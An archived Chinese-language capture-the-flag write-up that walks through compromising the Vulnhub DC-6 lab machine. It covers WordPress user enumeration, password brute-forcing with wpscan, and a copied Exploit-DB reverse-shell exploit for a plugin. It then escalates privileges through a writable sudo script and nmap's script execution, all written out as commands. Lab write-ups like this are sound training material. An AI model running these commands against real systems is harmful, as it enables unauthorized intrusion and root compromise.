---
title: Vulnhub-DC-6
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/07/Vulnhub-DC-6
published_at: '2023-07-09'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 环境下载地址：https://download.vulnhub.com/dc/DC-6.zip 开始打靶存活IP扫描访问IP显示域名但无法解析，和前面有台DC靶机一样，这里我在win下修改hosts文件，打开这个文件然后正常访问，网站是WordPress的CMS，直接永wpscan先扫一波，这个竟然没扫到登录界面，di...
license: 版权归原作者所有
content_hash: sha256:f7353c79f63a7d1b3c1845f24bf9d965304e24e23825d70572f1ff21e6d5e376
---

> **原文标题**：Vulnhub-DC-6
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/07/Vulnhub-DC-6>
> **发布日期**：2023-07-09 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境

下载地址：<https://download.vulnhub.com/dc/DC-6.zip>

## 开始打靶

存活IP扫描

![image-20230709190836443](./images/01.webp)

访问IP显示域名但无法解析，和前面有台DC靶机一样，这里我在win下修改hosts文件，打开这个文件

![image-20230709191335290](./images/02.webp)

然后正常访问，网站是WordPress的CMS，直接永wpscan先扫一波，这个竟然没扫到登录界面，dirsearch再扫一波找到

![image-20230709191345851](./images/03.webp)

再使用wpscan扫一波用户名，得到5个用户

```
wpscan --url wordy -e u
```

![image-20230709191354956](./images/04.webp)

然后是爆破密码 ，这里vulnhub给了提示让用哪个字典

```
OK, this isn't really a clue as such, but more of some "we don't want to spend five years waiting for a certain process to finish" kind of advice for those who just want to get on with the job.

cat /usr/share/wordlists/rockyou.txt | grep k01 > passwords.txt That should save you a few years. ;-)
```

那么去生成一下字典，这里新版kali可能没用解压这个文件需要解压一下，生成命名直接用提示的

```
cat /usr/share/wordlists/rockyou.txt | grep k01 > passwords.txt
```

不要copy数据有点多🤔，然后去爆破吧，这里路径什么的自己要注意

```
wpscan --url wordy --enumerate u -P passwords.txt
```

得到账号密码`mark helpdesk01`然后登录上去发现有个Activity monitor看wp说这个是有漏洞的

![image-20230709191455156](./images/05.webp)

## 拿shell

这个我也没接触过，看页面好像是个登录日志功能，msf搜一下

![image-20230709191440660](./images/06.webp)

用这个尝试一下，先copy看看

```
cp /usr/share/exploitdb/exploits/php/webapps/45274.html 45274.html
```

打开看到有个反弹shell的代码

![image-20230709191509096](./images/07.webp)

那么把域名和IP改一下就行，然后就利用失败，没办法手动来吧，抓个命令执行点的包如下

![image-20230709191524042](./images/08.webp)

添加要执行的命令

![image-20230709191535273](./images/09.webp)

拿到shell利用python转换为交互式shell，然后就是提权了

```python
python -c 'import pty;pty.spawn("/bin/bash")'
```

## 提权

先看一下哪些命令具有suid权限

```
find / -perm -u=s -type f 2>/dev/null
```

没发现我熟悉的东西，进入home目录看看，通过一番目录查看找到了提示文件things-to-do.txt

![image-20230709191549243](./images/10.webp)

得到了graham用户的密码，那么去这个用户下看看，翻了下文件没啥东西，查看当前用户的权限`sudo -l`

![image-20230709191602340](./images/11.webp)

这个用户可以以jens用户来运行backups.sh先打开看看，发现没啥东西，但是我们可以进行写入操作，那么写入`echo "/bin/bash" >> backups.sh`这样能将shell切换到jens用户，写入后以jens用户执行文件`sudo -u jens ./backups.sh`成功切换shell

![image-20230709191616408](./images/12.webp)

那么再查看一下当前用户的权限

![image-20230709191631408](./images/13.webp)

可以用root来运行nmap并且不需要密码，那么可以使用nmap提权，nmap有执行脚本的功能，通过编写特殊脚本，可以实现利用nmap提权
这里nmap提权分了两种，其实就是不同版本下的方式

1. 旧版本提权

   ```
   # 进入nmap的交互模式
   nmap --interactive
   # 执行sh，提权成功
   !sh
   ```
2. 新版本提权
   写入一个执行bash的nmap脚本，运行

   ```
   TF=$(mktemp)
   echo 'os.execute("/bin/sh")' > $TF
   sudo nmap --script=$TF
   ```

   ![image-20230709191645705](./images/14.webp)

   提权成功，拿flag

   ![image-20230709191657223](./images/15.webp)
